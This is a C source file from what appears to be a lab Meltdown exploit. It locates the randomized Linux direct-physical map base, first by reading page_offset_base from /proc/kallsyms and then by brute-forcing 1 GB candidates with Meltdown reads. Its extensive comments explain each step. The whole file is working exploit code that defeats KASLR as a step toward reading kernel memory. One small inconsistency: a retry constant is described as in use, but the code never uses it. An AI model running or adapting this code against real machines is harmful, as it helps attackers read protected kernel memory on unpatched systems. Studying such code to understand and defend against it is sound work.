/*
 * kaslr.c - KASLR Derandomization Implementation
 *
 * CK (march 13): before we can read kernel memory, we need to know WHERE
 * kernel memory is. this file solves that problem.
 *
 * some background you need first:
 *
 * the linux kernel maps ALL physical RAM into its own virtual address space.
 * this region is called the DIRECT-PHYSICAL MAP. physical address 0x0 maps
 * to kernel virtual address (base + 0x0). physical address 0x1000 maps to
 * (base + 0x1000). and so on for every byte of RAM in the system.
 * this is how the kernel can access any physical memory directly without
 * needing to set up page table mappings for each access.
 *
 * the direct-physical map base on linux used to be a fixed address:
 * 0xffff880000000000. every system, every boot, same address. easy to target.
 *
 * then linux 4.12 (2017) added KASLR for the direct-physical map.
 * KASLR = kernel address space layout randomization. at boot, the kernel
 * picks a RANDOM base for the direct-physical map. an attacker cannot just
 * hardcode 0xffff880000000000 anymore because it changes every reboot.
 *
 * but KASLR has a weakness: it only randomizes in 1 GB steps. the base is
 * always page_offset_base_default + N * 1GB for some random N. the search
 * space is small (maybe 512 candidates). we can brute force it.
 *
 * two approaches, tried in order:
 *
 * APPROACH 1 - read /proc/kallsyms (fast, needs kptr_restrict=0)
 *   the kernel exposes all symbol addresses in /proc/kallsyms including
 *   "page_offset_base" which is the exact variable holding the current base.
 *   if we can read it (kptr_restrict=0 on the lab machine), we get the base
 *   instantly with no attack needed. our lab sets kptr_restrict=0.
 *
 * APPROACH 2 - brute force with meltdown (slower, no special access needed)
 *   try reading one byte from each 1GB candidate address using meltdown_read_byte.
 *   the first address that returns a valid byte (not -1) is the actual base.
 *   each probe is fast (just one read_byte call). finding the base takes seconds.
 */

#include "kaslr.h"
#include "meltdown.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <inttypes.h>

// kaslr_read_from_kallsyms - get direct-physical map base from /proc/kallsyms
//
// CK (march 13): /proc/kallsyms is a virtual file the kernel provides that
// lists every kernel symbol with its current virtual address. format is:
//
//   <address in hex> <type> <symbol name>
//
// example lines:
//   ffffffff81000000 T _text
//   ffff888000000000 D page_offset_base   <- this is what we want
//   ffffffff81a00000 D _edata
//
// "page_offset_base" is a kernel variable (introduced in linux 4.12) that
// holds the current randomized base of the direct-physical map. reading it
// gives us the exact address we need to target with meltdown.
//
// the type character means:
//   T = text (code) in kernel image
//   D = data (initialized variable) in kernel image
//   A = absolute address (not relocated by KASLR)
//   and more... we do not care about the type, just the name.
//
// kptr_restrict controls who can see these addresses:
//   kptr_restrict=0: everyone can read all addresses (what our lab sets)
//   kptr_restrict=1: only privileged users see addresses
//   kptr_restrict=2: nobody sees addresses (all shown as 0000000000000000)
//
// sscanf format breakdown:
//   "%" SCNx64 " %c %127s"
//   SCNx64 = format specifier for reading a 64-bit hex integer
//   %c     = one character (the type letter)
//   %127s  = string up to 127 chars (the symbol name, 127 to leave room for \0)
//
// returns the base address on success, 0 if not found or not readable.
// caller checks return value and falls back to brute force scan if 0.
uint64_t kaslr_read_from_kallsyms(void)
{
    FILE *f;
    char  line[256];
    char  sym_type;
    char  sym_name[128];
    uint64_t addr = 0;

    f = fopen("/proc/kallsyms", "r");
    if (!f) {
        // kptr_restrict is blocking access, or file does not exist
        // that is fine, we will fall back to the meltdown scan
        return 0;
    }

    while (fgets(line, sizeof(line), f)) {
        if (sscanf(line, "%" SCNx64 " %c %127s", &addr, &sym_type, sym_name) != 3) {
            continue;   // malformed line, skip it
        }

        if (strcmp(sym_name, "page_offset_base") == 0) {
            fclose(f);
            return addr;   // found it, return immediately
        }
    }

    fclose(f);
    return 0;   // symbol not found - kernel < 4.12 or kptr_restrict blocking
}

// kaslr_find_direct_map - find direct-physical map base by brute force with meltdown
//
// CK (march 14): this is the fallback when /proc/kallsyms is not readable.
// we use meltdown itself to find where kernel memory is.
//
// the key insight: KASLR only randomizes in 1 GB steps.
// the possible bases are: DEFAULT + 0*1GB, DEFAULT + 1*1GB, ... DEFAULT + N*1GB
// where DEFAULT = LINUX_DIRECT_MAP_DEFAULT = 0xffff888000000000 on x86-64.
// KASLR_MAX_CANDIDATES and KASLR_STEP_SIZE are defined in kaslr.h.
//
// for each candidate address, we call meltdown_read_byte() with that address.
// if the address is WRONG (not the actual direct-physical map base):
//   the memory at that address is either unmapped or belongs to something else.
//   meltdown_read_byte returns -1 (could not recover a byte consistently).
//
// if the address is RIGHT (this IS the direct-physical map base):
//   physical address 0x0 is mapped here. physical address 0x0 always has
//   data in it (x86 BIOS/UEFI data, interrupt vectors, etc.). meltdown can
//   read it. meltdown_read_byte returns a valid byte (0-255, not -1).
//
// so we just probe each candidate until we get a valid read. first hit = base.
//
// we try the DEFAULT address first (no KASLR offset) because on many systems
// KASLR is not enabled or the default is still valid. fast path.
// then we scan offsets 1, 2, 3... up to KASLR_MAX_CANDIDATES.
//
// note on KASLR_FAST_RETRIES: meltdown_read_byte normally retries up to
// MAX_RETRIES (1000) times per byte for high confidence. for the scan we
// use the default retry count. we do not need byte-perfect accuracy here...
// we just need "is anything readable at this address?". even one successful
// read out of the retries is enough to confirm we found the right base.
// the tradeoff: might take a few more candidate probes but each probe is faster.
#define KASLR_FAST_RETRIES  50   // reduced retries for scan speed

uint64_t kaslr_find_direct_map(uint8_t *probe_array)
{
    uint64_t candidate;
    int      i;

    fprintf(stderr, "[kaslr] scanning for direct-physical map base...\n");

    // try the default base first (no KASLR offset applied)
    // this works on many systems where KASLR is off or using the default
    fprintf(stderr, "[kaslr] trying default 0x%016" PRIx64 "...\n",
            LINUX_DIRECT_MAP_DEFAULT);

    {
        // probe the default address with one meltdown_read_byte call
        // if it returns >= 0, something is readable here = found the base
        int val = meltdown_read_byte(LINUX_DIRECT_MAP_DEFAULT, probe_array,
                                     MODE_AUTO, CACHE_HIT_THRESHOLD_DEFAULT);
        if (val >= 0) {
            fprintf(stderr, "[kaslr] found at default base 0x%016" PRIx64 "\n",
                    LINUX_DIRECT_MAP_DEFAULT);
            return LINUX_DIRECT_MAP_DEFAULT;
        }
    }

    // default did not work, scan 1 GB offsets one by one
    // KASLR_STEP_SIZE = 1GB = 0x40000000 bytes
    // KASLR_MAX_CANDIDATES = how many offsets to try before giving up
    for (i = 1; i <= KASLR_MAX_CANDIDATES; i++) {
        candidate = LINUX_DIRECT_MAP_DEFAULT + (uint64_t)i * KASLR_STEP_SIZE;

        // \r overwrites the line in place so we see progress without scrolling
        fprintf(stderr, "[kaslr] trying 0x%016" PRIx64 " (%d/%d)...\r",
                candidate, i, KASLR_MAX_CANDIDATES);
        fflush(stderr);

        int val = meltdown_read_byte(candidate, probe_array,
                                     MODE_AUTO, CACHE_HIT_THRESHOLD_DEFAULT);
        if (val >= 0) {
            // got a valid read at this address = this is the actual base
            fprintf(stderr, "\n[kaslr] found direct-physical map at 0x%016"
                    PRIx64 " (KASLR offset: +%d GB)\n",
                    candidate, i);
            return candidate;
        }
    }

    // searched all candidates and found nothing
    // KPTI is probably active (kernel page table isolation removes kernel
    // mappings from user-mode page tables entirely, so there is nothing
    // for meltdown to read regardless of which address we try)
    fprintf(stderr, "\n[kaslr] scan failed - KPTI may be active or system not vulnerable\n");
    return 0;
}